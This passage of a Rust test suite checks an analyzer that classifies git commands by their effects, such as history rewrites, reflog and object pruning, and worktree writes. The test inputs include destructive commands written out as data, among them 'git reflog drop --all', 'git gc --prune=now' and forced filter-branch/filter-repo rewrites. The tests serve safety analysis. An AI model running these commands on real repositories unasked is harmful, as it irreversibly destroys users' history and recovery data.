            plan.coverage.level(&Domain::new("process")),
            Some(CoverageLevel::Partial)
        );
    }
    let plan = analyze(&["git", "commit", "--amend", "-m", "fix"], Some("/w"));
    assert!(
        plan.effects
            .iter()
            .any(|effect| effect.operation.0 == "git.history_rewrite_request")
    );
    // A known control spelled in a way the model does not read, or an
    // attached value Git accepts, keeps the request it may be, marked.
    for argv in [
        ["git", "commit", "--amend=false", "-m", "fix"].as_slice(),
        ["git", "commit", "--amend", "-m"].as_slice(),
        ["git", "rebase", "--force=false", "main"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.history_rewrite_request", "options_unknown"),
            Some(AttrValue::Bool(true)),
            "{argv:?}"
        );
    }
    let signed = analyze(&["git", "rebase", "-Skey", "main"], Some("/w"));
    assert_eq!(
        attr(&signed, "git.history_rewrite_request", "options_unknown"),
        None
    );
    assert!(signed.boundaries.iter().any(|boundary| {
        boundary.reason.as_str() == "model_coverage"
            && boundary
                .detail
                .as_deref()
                .is_some_and(|detail| detail.contains("-S"))
    }));
    // An optional value Git reads attached is a known spelling.
    let plan = analyze(
        &[
            "git",
            "commit",
            "--amend",
            "--untracked-files=no",
            "--no-edit",
        ],
        Some("/w"),
    );
    assert_eq!(
        attr(&plan, "git.history_rewrite_request", "options_unknown"),
        None
    );
    for argv in [
        // Git prints the usage and exits before it amends anything.
        ["git", "commit", "--amend", "-h"].as_slice(),
        ["git", "commit", "--amend", "--help"].as_slice(),
        ["git", "rebase", "-h", "main"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            !plan.effects.iter().any(|effect| {
                effect.operation.0 == "git.history_rewrite_request"
                    && effect.request_assurance == effinterp_proto::RequestAssurance::Exact
            }),
            "a help request was certified: {argv:?}"
        );
    }
}

#[test]
fn git_pull_rebase_respects_option_and_operand_order() {
    // An unknown option used to erase the last valid rebase mode. A mode
    // inside a server option value or after the separator cannot change it.
    for (args, rewrite) in [
        (&["--unknown", "--rebase", "origin", "main"][..], true),
        (
            &[
                "--rebase",
                "--server-opt",
                "--no-rebase",
                "origin",
                "main",
                "--unknown",
            ],
            true,
        ),
        (
            &["--rebase", "origin", "main", "--unknown", "--no-rebase"],
            false,
        ),
        (&["--rebase", "--rebase=bad", "origin", "main"], true),
        (&["--rebase", "--", "origin", "--dry-run"], true),
        (&["--jobs", "--rebase", "origin", "main"], true),
        (
            &["--rebase", "--ff-only", "origin", "main", "--unknown"],
            false,
        ),
        (
            &["--rebase", "--ff-only", "--no-ff", "origin", "main"],
            true,
        ),
        (&["--rebase", "origin", "main", "--dry-run"], false),
        (&["--rebase", "origin", "main", "--help"], false),
    ] {
        let argv: Vec<_> = ["git", "-C", "checkout", "pull"]
            .into_iter()
            .chain(args.iter().copied())
            .collect();
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            has_effect(&plan, "git.history_rewrite_request", "/w/checkout"),
            rewrite,
            "{argv:?}"
        );
        if args
            .last()
            .is_some_and(|word| matches!(*word, "--dry-run" | "--help"))
            && !rewrite
        {
            assert!(
                !has_effect(&plan, "git.worktree_write", "/w/checkout"),
                "{argv:?}"
            );
        }
    }
}

#[test]
fn git_pull_preview_keeps_established_argument_roles_with_dynamic_values() {
    // A variable in an attached value or refspec used to erase the preview
    // and claim a worktree write. A whole unknown word could still be a mode.
    for (arguments, preview) in [
        (
            r#"--dry-run --server-option="client-$value" origin main"#,
            true,
        ),
        (
            r#"--dry-run --server-option "client-$value" origin main"#,
            true,
        ),
        (r#"--dry-run -o"client-$value" origin main"#, true),
        (r#"--dry-run --unknown origin "refs/heads/$value""#, true),
        (r#"--dry-run --rebase="$value" origin main"#, true),
        (r#"--dry-run "$value" origin main"#, false),
        (r#"-o"$value" --dry-run origin main"#, false),
    ] {
        let source = format!("read value; git pull {arguments}");
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.clone(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert!(
            command_effects(&plan)
                .iter()
                .any(|effect| effect.operation.0 == "network.download"),
            "{source}"
        );
        for operation in ["git.remote_sync", "git.worktree_write"] {
            assert_eq!(
                has_effect(&plan, operation, "/w"),
                !preview,
                "{source}: {operation}"
            );
        }
    }
}

#[test]
fn git_rewrites_only_where_the_command_replays_commits() {
    // git-rebase(1)'s in-progress actions and git-filter-repo's reporting
    // modes leave history alone; claiming a rewrite for them is a false
    // destructive effect.
    for argv in [
        ["git", "rebase", "--quit"].as_slice(),
        ["git", "rebase", "--edit-todo"].as_slice(),
        ["git", "rebase", "--show-current-patch"].as_slice(),
        ["git", "filter-repo", "--analyze"].as_slice(),
        ["git", "filter-repo", "--dry-run", "--force"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.read", "/w"), "{argv:?}");
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0.starts_with("git.history_rewrite")),
            "{argv:?}"
        );
        if argv[1] == "filter-repo" {
            assert!(has_boundary(&plan, "model_coverage"), "{argv:?}");
        } else {
            assert!(plan.boundaries.is_empty(), "{argv:?}");
        }
    }
    for argv in [
        ["git", "filter-repo", "--version"].as_slice(),
        ["git", "filter-repo", "--force", "--help"].as_slice(),
        ["git", "rebase", "--help"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(command_effects(&plan).is_empty(), "{argv:?}");
        assert!(plan.boundaries.is_empty(), "{argv:?}");
    }
    // Restoring the pre-rebase state moves the branch and worktree back, and
    // git still runs hooks while doing it.
    let plan = analyze(&["git", "rebase", "--abort"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_write", "/w"));
    assert!(has_effect(&plan, "git.ref_update", "/w"));
    assert!(has_boundary(&plan, "unmodeled_hooks"));
    for (sub, invalid_mode) in [
        ("rebase", "--quit=false"),
        ("rebase", "--show-current-patch=false"),
        ("filter-repo", "--version=false"),
        ("filter-repo", "--dry-run=false"),
        ("filter-repo", "--help=false"),
    ] {
        let plan = analyze(&["git", sub, invalid_mode], Some("/w"));
        assert!(has_effect(&plan, "git.history_rewrite_request", "/w"));
        assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    }
    // Replaying commits still rewrites.
    for argv in [
        ["git", "rebase", "--continue"].as_slice(),
        ["git", "rebase", "main"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.history_rewrite", "/w"), "{argv:?}");
    }
    // Regression: a documented filter option left the forced rewrite
    // unproven, so git-rewrite-force went silent on the realistic
    // filter-branch and filter-repo forms. Filter code stays a boundary, and
    // a filter-option value is never read as a revision.
    for argv in [
        [
            "git",
            "filter-branch",
            "-f",
            "--tree-filter",
            "rm -f .env",
            "HEAD",
        ]
        .as_slice(),
        [
            "git",
            "filter-branch",
            "--force",
            "--index-filter",
            "git rm --cached x",
            "--",
            "--all",
        ]
        .as_slice(),
        [
            "git",
            "filter-branch",
            "-f",
            "--subdirectory-filter",
            "lib",
            "--",
            "--all",
        ]
        .as_slice(),
        ["git", "filter-repo", "--mailmap", ".mailmap", "--force"].as_slice(),
        [
            "git",
            "filter-repo",
            "--force",
            "--strip-blobs-bigger-than",
            "10M",
        ]
        .as_slice(),
        [
            "git",
            "filter-repo",
            "--force",
            "--path-rename",
            "old/:new/",
        ]
        .as_slice(),
        ["git-filter-repo", "--force", "--path", "src/"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.history_rewrite_request")
            .unwrap_or_else(|| panic!("{argv:?}"));
        assert_eq!(
            request.attributes.get("force"),
            Some(&AttrValue::Bool(true)),
            "{argv:?}"
        );
        assert_eq!(
            request.attributes.get("target_complete"),
            Some(&AttrValue::Bool(true)),
            "{argv:?}"
        );
        assert_eq!(
            has_boundary(&plan, "unmodeled_inline_code"),
            argv.iter()
                .any(|word| word.ends_with("-filter") && *word != "--subdirectory-filter"),
            "{argv:?}"
        );
    }
    assert!(has_effect(
        &analyze(
            &["git", "filter-repo", "--force", "--mailmap", "names"],
            Some("/w")
        ),
        "filesystem.read",
        "/w/names"
    ));
    // The script rejects these option spellings. The history rewrite and its
    // force control still describe the request.
    for argv in [
        ["git", "filter-branch", "--tree-filter=true", "HEAD"].as_slice(),
        ["git", "filter-branch", "--tree", "true", "HEAD"].as_slice(),
        ["git", "filter-branch", "-d", "/w", "--dry-run"].as_slice(),
        [
            "git",
            "filter-branch",
            "-f",
            "-d",
            "/w",
            "--no-force",
            "HEAD",
        ]
        .as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            has_effect(&plan, "git.history_rewrite_request", "/w"),
            "{argv:?}"
        );
        assert_eq!(
            has_effect(&plan, "filesystem.delete", "/w"),
            argv.contains(&"-f"),
            "{argv:?}"
        );
        assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    }
    // Only `--force` removes an existing scratch directory, and only the last
    // `-d` names it; without force an existing one stops the rewrite.
    for (argv, deleted) in [
        (
            ["git", "filter-branch", "-d", "/w", "HEAD"].as_slice(),
            None,
        ),
        (
            [
                "git",
                "filter-branch",
                "-f",
                "-d",
                "/w",
                "-d",
                "scratch",
                "HEAD",
            ]
            .as_slice(),
            Some("/w/scratch"),
        ),
    ] {
        let plan = analyze(argv, Some("/w"));
        let deletes: Vec<_> = plan
            .effects
            .iter()
            .filter(|effect| effect.operation.0 == "filesystem.delete")
            .map(|effect| display_resource(&effect.resource))
            .collect();
        assert_eq!(
            deletes,
            deleted
                .map(|path| format!("fs:{path}"))
                .into_iter()
                .collect::<Vec<_>>(),
            "{argv:?}"
        );
    }
}

#[test]
fn git_filter_repo_keeps_the_rewrite_when_a_value_is_missing() {
    let wrapped = Engine::new()
        .analyze(&Subject::Shell {
            source: "env git filter-repo --force --path src --zz-unknown".into(),
            cwd: Some("/w".into()),
            context: HostContext::default(),
        })
        .unwrap();
    assert!(
        wrapped.effects.iter().any(|effect| {
            effect.operation.as_str() == "git.history_rewrite_request"
                && effect.attributes.get("force") == Some(&AttrValue::Bool(true))
                && effect.attributes.get("target_complete") == Some(&AttrValue::Bool(true))
        }),
        "the wrapper must keep the resolved request from the reading without the rejected word"
    );
    for argv in [
        vec!["git", "filter-repo", "--force", "--replace-text", "--help"],
        vec!["git", "filter-repo", "--force", "--replace-text"],
        vec!["git", "filter-repo", "--replace-text", "-f"],
        vec!["git", "filter-repo", "--path", "--force"],
        vec!["git", "filter-repo", "--path"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(
            has_effect(&plan, "git.history_rewrite_request", "/w"),
            "{argv:?}"
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.read")
        );
        assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    }
    for (args, path) in [
        (vec!["--replace-text", "expressions"], "/w/expressions"),
        (vec!["--replace-text=--help"], "/w/--help"),
        (vec!["--replace-text", "-.5"], "/w/-.5"),
        (vec!["--replace-text", "-file name"], "/w/-file name"),
        (
            vec!["--path", "--replace-text", "expressions"],
            "/w/expressions",
        ),
    ] {
        let mut argv = vec!["git", "filter-repo", "--force"];
        argv.extend(args);
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "filesystem.read", path), "{argv:?}");
        assert!(
            has_effect(&plan, "git.history_rewrite_request", "/w"),
            "{argv:?}"
        );
    }
    for (options, rejected) in [
        (vec!["--replace-refs", "update-and-add"], false),
        (vec!["--replace-refs=delete-no-add"], false),
        (vec!["--replace-refs", "old-default"], false),
        (vec!["--replace-refs=unrecognized-mode"], true),
        (vec!["--replace-refs"], true),
    ] {
        let mut argv = vec!["git", "filter-repo", "--force", "--path", "docs/"];
        argv.extend(options);
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "git.history_rewrite_request", "/w"));
        assert_eq!(
            attr(&plan, "git.history_rewrite_request", "target_complete"),
            Some(AttrValue::Bool(!rejected)),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "process.exec", "argument_rejection").is_some(),
            rejected,
            "{argv:?}"
        );
    }
    let plan = analyze(
        &["git", "filter-repo", "--force", "--dry-run", "--path"],
        Some("/w"),
    );
    assert!(has_effect(&plan, "git.read", "/w"));
    assert!(!has_effect(&plan, "git.history_rewrite_request", "/w"));
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
}

#[test]
fn git_pathless_command_with_relative_ambient_cwd_stays_symbolic() {
    // A relative cwd is discovery's script-directory assumption, not a path
    // the command names: `git push` in script/release must not fabricate a
    // repo resource at <cwd>/script.
    let plan = analyze(&["git", "push"], Some("script"));
    let push = plan
        .effects
        .iter()
        .find(|e| e.operation.0 == "git.remote_sync")
        .expect("push emits remote_sync");
    assert!(
        matches!(&push.resource, ResourceExpr::Concrete {
            identity: ResourceIdentity::GitRepository {
                worktree: Some(worktree),
                git_dir: None,
                pathspec: None,
            }
        } if matches!(worktree.as_ref(), ResourceExpr::Parameter { name } if name == "cwd")),
        "got {:?}",
        push.resource
    );
}

#[test]
fn git_repository_identity_keeps_worktree_git_dir_and_pathspec_distinct() {
    let plan = analyze(
        &[
            "git",
            "-C",
            "/repo",
            "--work-tree",
            "work",
            "--git-dir",
            "metadata",
            "restore",
            "src/lib.rs",
        ],
        Some("/w"),
    );
    let effect = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.worktree_discard")
        .unwrap();
    assert!(matches!(&effect.resource, ResourceExpr::Concrete {
        identity: ResourceIdentity::GitRepository {
            worktree: Some(worktree),
            git_dir: Some(git_dir),
            pathspec: Some(pathspec),
        }
    } if matches!(worktree.as_ref(), ResourceExpr::Concrete {
        identity: ResourceIdentity::FsPath { path }
    } if path == "/repo/work")
        && matches!(git_dir.as_ref(), ResourceExpr::Concrete {
            identity: ResourceIdentity::FsPath { path }
        } if path == "/repo/metadata")
        && matches!(pathspec.as_ref(), ResourceExpr::Concrete {
            identity: ResourceIdentity::FsPath { path }
        } if path == "src/lib.rs")));
}

#[test]
fn git_symbolic_dash_c_remains_nested_in_the_repository_identity() {
    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: "git -C \"$DIR\" status".into(),
            cwd: None,
            context: Default::default(),
        })
        .unwrap();
    validate_plan(&plan).unwrap();
    assert!(plan.effects.iter().any(|effect| {
        effect.operation.0 == "git.read"
            && matches!(&effect.resource, ResourceExpr::Concrete {
                identity: ResourceIdentity::GitRepository {
                    worktree: Some(worktree),
                    git_dir: None,
                    pathspec: None,
                }
            } if matches!(worktree.as_ref(), ResourceExpr::Environment { name } if name == "DIR"))
    }));
}

#[test]
fn git_clone_writes_dest_and_downloads() {
    let plan = analyze(&["git", "clone", "https://x.com/r.git"], Some("/w"));
    assert!(has_effect(
        &plan,
        "network.download",
        "net:https://x.com/r.git"
    ));
    assert!(has_effect(&plan, "filesystem.write", "/w/r"));

    let plan = analyze(
        &["git", "clone", "https://x.com/r.git", "custom"],
        Some("/w"),
    );
    assert!(has_effect(&plan, "filesystem.write", "/w/custom"));
}

#[test]
fn git_clone_bare_selects_the_repository_directory() {
    for (options, destination) in [
        (&["--bare"][..], "/w/r.git"),
        (&["--mirror"][..], "/w/r.git"),
        (&["--mirror", "--no-mirror"][..], "/w/r"),
        (&["--bare", "--no-bare", "--mirror"][..], "/w/r.git"),
    ] {
        let argv = [&["git", "clone"][..], options, &["https://x.com/r.git"]].concat();
        let plan = analyze(&argv, Some("/w"));
        assert!(
            has_effect(&plan, "filesystem.write", destination),
            "{argv:?}"
        );
    }
    let plan = analyze(
        &[
            "git",
            "clone",
            "--bare",
            "https://x.com/r.git",
            "./named.git",
        ],
        Some("/w"),
    );
    assert!(has_effect(&plan, "filesystem.write", "/w/named.git"));
    assert!(!has_effect(&plan, "filesystem.write", "/w/named"));
}

#[test]
fn git_nested_read_options_follow_their_upstream_parser() {
    for argv in [
        &["git", "stash", "list", "--decorate=short", "-3"][..],
        &["git", "reflog", "show", "--decorate=short", "-2"][..],
        &["git", "reflog", "-2"][..],
        &["git", "remote", "--verb", "get-url", "--push", "origin"][..],
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.read", "/w"), "{argv:?}");
        assert!(!has_boundary(&plan, "unrecognized_arguments"), "{argv:?}");
    }
}

#[test]
fn git_config_accesses_the_effective_named_file() {
    let read = analyze(
        &[
            "git",
            "config",
            "get",
            "--file",
            "old.cfg",
            "-f./selected.cfg",
            "fixture.name",
        ],
        Some("/w"),
    );
    assert!(has_effect(&read, "filesystem.read", "/w/selected.cfg"));
    assert!(!has_effect(&read, "filesystem.read", "/w/old.cfg"));

    let write = analyze(
        &[
            "git",
            "config",
            "set",
            "--file=./selected.cfg",
            "fixture.name",
            "sample",
        ],
        Some("/w"),
    );
    assert!(has_effect(&write, "filesystem.write", "/w/selected.cfg"));

    let cleared = analyze(
        &[
            "git",
            "config",
            "get",
            "--file=./selected.cfg",
            "--no-file",
            "fixture.name",
        ],
        Some("/w"),
    );
    assert!(!has_effect(&cleared, "filesystem.read", "/w/selected.cfg"));
    let stdin = analyze(
        &["git", "config", "get", "--file", "-", "remote.origin.url"],
        Some("/w"),
    );
    assert!(
        !ops(&stdin)
            .iter()
            .any(|(operation, _)| *operation == "filesystem.read")
    );

    let missing_key = analyze(
        &["git", "config", "get", "--file", "./selected.cfg"],
        Some("/w"),
    );
    assert!(!has_effect(
        &missing_key,
        "filesystem.read",
        "/w/selected.cfg"
    ));
}

#[test]
fn git_merge_no_commit_preserves_possible_fast_forward() {
    for (options, updates_ref) in [
        (&["--no-commit"][..], true),
        (&["--no-commit", "--no-ff"][..], false),
        (&["--no-ff", "--no-commit", "--ff-only"][..], true),
        (&["--squash", "--commit"][..], false),
    ] {
        let argv = [&["git", "merge"][..], options, &["topic"]].concat();
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "git.worktree_write", "/w"), "{argv:?}");
        assert_eq!(
            has_effect(&plan, "git.ref_update", "/w"),
            updates_ref,
            "{argv:?}"
        );
    }
}

#[test]
fn git_fetch_preview_flags_are_independent() {
    for argv in [
        ["git", "fetch", "--dry-run", "--no-negotiate-only", "origin"],
        ["git", "fetch", "--no-negotiate-only", "--dry-run", "origin"],
        ["git", "fetch", "--no-dry-run", "--negotiate-only", "origin"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(
            ops(&plan)
                .iter()
                .any(|(operation, _)| *operation == "network.download")
        );
        assert!(!has_effect(&plan, "git.remote_sync", "/w"), "{argv:?}");
    }
}

#[test]
fn git_filter_repo_preview_keeps_file_effects_and_separates_force() {
    let rewrite = analyze(
        &["git-filter-repo", "--no-ff", "--path", "src/"],
        Some("/w"),
    );
    assert_eq!(
        attr(&rewrite, "git.history_rewrite_request", "force"),
        Some(AttrValue::Bool(false))
    );
    let forced = analyze(&["git-filter-repo", "--force", "--no-ff"], Some("/w"));
    assert_eq!(
        attr(&forced, "git.history_rewrite_request", "force"),
        Some(AttrValue::Bool(true))
    );

    let preview = analyze(
        &[
            "./git-filter-repo",
            "--dry-run",
            "--replace-text",
            "rules",
            "--use-mailmap",
        ],
        Some("/w"),
    );
    assert!(has_effect(&preview, "filesystem.read", "/w/rules"));
    assert!(has_effect(&preview, "filesystem.read", "/w/.mailmap"));
    assert!(!has_effect(&preview, "git.history_rewrite", "/w"));
    assert!(
        !ops(&preview)
            .iter()
            .any(|(op, _)| *op == "filesystem.write")
    );
    assert!(preview.boundaries.iter().any(|boundary| {
        boundary.reason == effinterp_proto::BoundaryReason::MODEL_COVERAGE
            && boundary
                .detail
                .as_deref()
                .is_some_and(|detail| detail.contains("--dry-run"))
    }));

    let explicit_dir = analyze(
        &[
            "git",
            "--git-dir=/w/admin",
            "filter-repo",
            "--dry-run",
            "--stdin",
        ],
        Some("/w"),
    );
    assert!(has_effect(
        &explicit_dir,
        "filesystem.write",
        "/w/admin/filter-repo/fast-export.filtered"
    ));
    assert!(!has_effect(
        &explicit_dir,
        "filesystem.write",
        "/w/admin/filter-repo/fast-export.original"
    ));

    let report = analyze(
        &[
            "git-filter-repo",
            "--analyze",
            "--report-dir",
            "./report",
            "--use-mailmap",
            "--mailmap=authors",
        ],
        Some("/w"),
    );
    assert!(has_effect(&report, "filesystem.read", "/w/authors"));
    assert!(!has_effect(&report, "filesystem.read", "/w/.mailmap"));
    assert!(has_effect(&report, "filesystem.write", "/w/report"));
    assert!(!has_effect(&report, "git.history_rewrite", "/w"));

    let invalid = analyze(&["git-filter-repo", "--use-mailmap=other"], Some("/w"));
    assert!(!has_effect(&invalid, "filesystem.read", "/w/other"));
    assert!(has_boundary(&invalid, "model_coverage"));
}

#[test]
fn git_gc_prune_semantics() {
    for flag in ["-h", "--help"] {
        let plan = analyze(&["git", "gc", flag], Some("/w"));
        assert!(
            !plan.effects.iter().any(|effect| matches!(
                effect.operation.0.as_str(),
                "git.read" | "git.recovery_destroy" | "git.recovery_destroy_request"
            )),
            "{flag}: {:?}",
            plan.effects
        );
    }

    let plan = analyze(&["git", "gc"], Some("/w"));
    assert_eq!(attr(&plan, "git.recovery_destroy", "immediate"), None);
    assert!(
        plan.effects
            .iter()
            .any(|effect| effect.operation.0 == "git.recovery_destroy_request")
    );
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "scope"),
        Some(AttrValue::String("named".into()))
    );

    let plan = analyze(&["git", "-c", "gc.pruneExpire=now", "gc"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.recovery_destroy", "immediate"),
        Some(AttrValue::Bool(true))
    );

    // What the collection destroys: the expiry selector and the repack
    // effort, so routine gc stays separable from a history-affecting one.
    let plan = analyze(&["git", "gc", "--aggressive"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "aggressive"),
        Some(AttrValue::Bool(true))
    );
    let plan = analyze(&["git", "gc", "--prune=2.weeks.ago"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "prune"),
        Some(AttrValue::String("2.weeks.ago".into()))
    );
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "immediate"),
        Some(AttrValue::Bool(false))
    );
    for value in ["now", "all", "0"] {
        let plan = analyze(&["git", "gc", &format!("--prune={value}")], Some("/w"));
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", "immediate"),
            Some(AttrValue::Bool(true)),
            "--prune={value}"
        );
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", "scope"),
            Some(AttrValue::String("whole".into())),
            "--prune={value}"
        );
    }

    let plan = analyze(&["git", "prune", "--dry-run"], Some("/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.recovery_destroy_request")
    );
    let plan = analyze(&["git", "prune"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "immediate"),
        Some(AttrValue::Bool(true))
    );
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "scope"),
        Some(AttrValue::String("whole".into()))
    );
    for argv in [
        ["git", "prune", "--expire=now"].as_slice(),
        ["git", "prune", "--expire", "now"].as_slice(),
    ] {
        assert_eq!(
            attr(
                &analyze(argv, Some("/w")),
                "git.recovery_destroy_request",
                "immediate"
            ),
            Some(AttrValue::Bool(true)),
            "{argv:?}"
        );
    }
    let invalid = analyze(&["git", "gc", "junk"], Some("/w"));
    assert!(
        !invalid
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.recovery_destroy_request")
    );

    for flag in ["--dry-run", "-n"] {
        for (refs, scope) in [
            (vec!["--all"], "whole"),
            (vec!["HEAD"], "named"),
            (vec!["HEAD", "refs/heads/topic"], "named"),
        ] {
            let mut argv = vec!["git", "reflog", "expire", flag, "--expire=now"];
            argv.extend(refs);
            let plan = analyze(&argv, Some("/w"));
            for (key, value) in [
                ("action", AttrValue::String("expire".into())),
                ("scope", AttrValue::String(scope.into())),
                ("dry_run", AttrValue::Bool(true)),
            ] {
                assert_eq!(
                    attr(&plan, "git.recovery_destroy", key),
                    Some(value),
                    "{argv:?}"
                );
            }
            assert!(
                !plan
                    .effects
                    .iter()
                    .any(|effect| effect.operation.0 == "git.recovery_destroy_request")
            );
        }
    }
    let plan = analyze(&["git", "reflog", "expire", "--all"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.recovery_destroy", "scope"),
        Some(AttrValue::String("whole".into()))
    );
    assert_eq!(
        attr(&plan, "git.recovery_destroy", "dry_run"),
        Some(AttrValue::Bool(false))
    );
    let plan = analyze(
        &["git", "reflog", "expire", "--unknown", "HEAD"],
        Some("/w"),
    );
    assert_eq!(
        attr(&plan, "git.recovery_destroy", "scope"),
        Some(AttrValue::String("named".into()))
    );
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    let symbolic = Engine::new()
        .analyze(&Subject::Shell {
            source: "git reflog expire --expire=now \"$REF\"".into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    let request = symbolic
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.recovery_destroy_request")
        .expect("reflog recovery request");
    assert_eq!(
        request.attributes.get("target_complete"),
        Some(&AttrValue::Bool(false))
    );
    assert_eq!(
        request.attributes.get("scope"),
        Some(&AttrValue::String("named".into()))
    );
    let no_all = analyze(&["git", "reflog", "expire", "--expire=now"], Some("/w"));
    assert_eq!(
        attr(&no_all, "git.recovery_destroy_request", "scope"),
        Some(AttrValue::String("named".into()))
    );
}

#[test]
fn git_worktree_prune_detached_expire_value() {
    for argv in [
        ["git", "worktree", "prune", "--expire", "now"].as_slice(),
        ["git", "worktree", "prune", "--expire=now"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "discard_mode"),
            Some(AttrValue::String("worktree_prune".into())),
            "{argv:?}"
        );
    }
    let plan = analyze(
        &["git", "worktree", "prune", "--expire", "now", "extra"],
        Some("/w"),
    );
    assert_eq!(
        attr(&plan, "git.worktree_discard_request", "discard_mode"),
        None
    );
}

#[test]
fn git_gc_no_prune_still_expires_reflogs() {
    for (argv, aggressive) in [
        (["git", "gc", "--no-prune"].as_slice(), false),
        (["git", "gc", "--no-prune", "--aggressive"].as_slice(), true),
        (["git", "gc", "--prune=now", "--no-prune"].as_slice(), false),
        (
            ["git", "-c", "gc.pruneExpire=now", "gc", "--no-prune"].as_slice(),
            false,
        ),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.recovery_destroy", "/w"), "{argv:?}");
        assert!(!has_effect(&plan, "git.read", "/w"), "{argv:?}");
        for (key, value) in [
            ("immediate", Some(AttrValue::Bool(false))),
            ("aggressive", Some(AttrValue::Bool(aggressive))),
            ("scope", Some(AttrValue::String("named".into()))),
            ("prune", None),
        ] {
            assert_eq!(
                attr(&plan, "git.recovery_destroy_request", key),
                value,
                "{argv:?} {key}"
            );
        }
    }
    let plan = analyze(&["git", "gc", "--no-prune", "--prune=now"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "immediate"),
        Some(AttrValue::Bool(true))
    );
}

#[test]
fn git_expiry_selector_last_value_wins_in_any_case() {
    for (argv, immediate) in [
        (
            ["git", "gc", "--prune=now", "--prune=never"].as_slice(),
            false,
        ),
        (
            ["git", "gc", "--prune=never", "--prune=now"].as_slice(),
            true,
        ),
        (["git", "-c", "gc.pruneExpire=NOW", "gc"].as_slice(), true),
        (["git", "prune", "--expire=NOW"].as_slice(), true),
        (
            [
                "git",
                "reflog",
                "expire",
                "--all",
                "--expire=now",
                "--expire=never",
            ]
            .as_slice(),
            false,
        ),
        (
            [
                "git",
                "reflog",
                "expire",
                "--all",
                "--expire=never",
                "--expire=now",
            ]
            .as_slice(),
            true,
        ),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", "immediate"),
            Some(AttrValue::Bool(immediate)),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", "scope"),
            Some(AttrValue::String(
                if immediate { "whole" } else { "named" }.into()
            )),
            "{argv:?}"
        );
    }
}

#[test]
fn git_reflog_expire_all_ignores_named_refs() {
    // git expires every reflog `--all` selects before it reports an empty
    // ref as pointing nowhere.
    for named in ["HEAD", ""] {
        let plan = analyze(
            &["git", "reflog", "expire", "--all", "--expire=now", named],
            Some("/w"),
        );
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", "scope"),
            Some(AttrValue::String("whole".into()))
        );
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", "broad"),
            Some(AttrValue::Bool(true))
        );
    }
    // The action is only the word right after `reflog`; otherwise git
    // shows the reflog of the words it was given.
    let plan = analyze(
        &["git", "reflog", "--all", "expire", "--expire=now"],
        Some("/w"),
    );
    assert!(has_effect(&plan, "git.read", "/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| { effect.operation.0.starts_with("git.recovery_destroy") })
    );
    // `drop` (git 2.50) and `write` (git 2.52) change reflogs; they keep
    // the recovery evidence and never read as `reflog show`.
    for action in ["drop", "write"] {
        let plan = analyze(&["git", "reflog", action, "--all"], Some("/w"));
        assert!(
            attr(&plan, "git.recovery_destroy", "reflog").is_some(),
            "{action}"
        );
        assert!(!has_effect(&plan, "git.read", "/w"), "{action}");
    }
    // `drop --all` deletes every reflog outright, whatever its entries' age.
    let plan = analyze(&["git", "reflog", "drop", "--all"], Some("/w"));
    for (key, value) in [
        ("scope", AttrValue::String("whole".into())),
        ("broad", AttrValue::Bool(true)),
    ] {
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", key),
            Some(value)
        );
    }
    // `-C ''` stays in the cwd, and gc reads only its last `--prune`.
    for argv in [
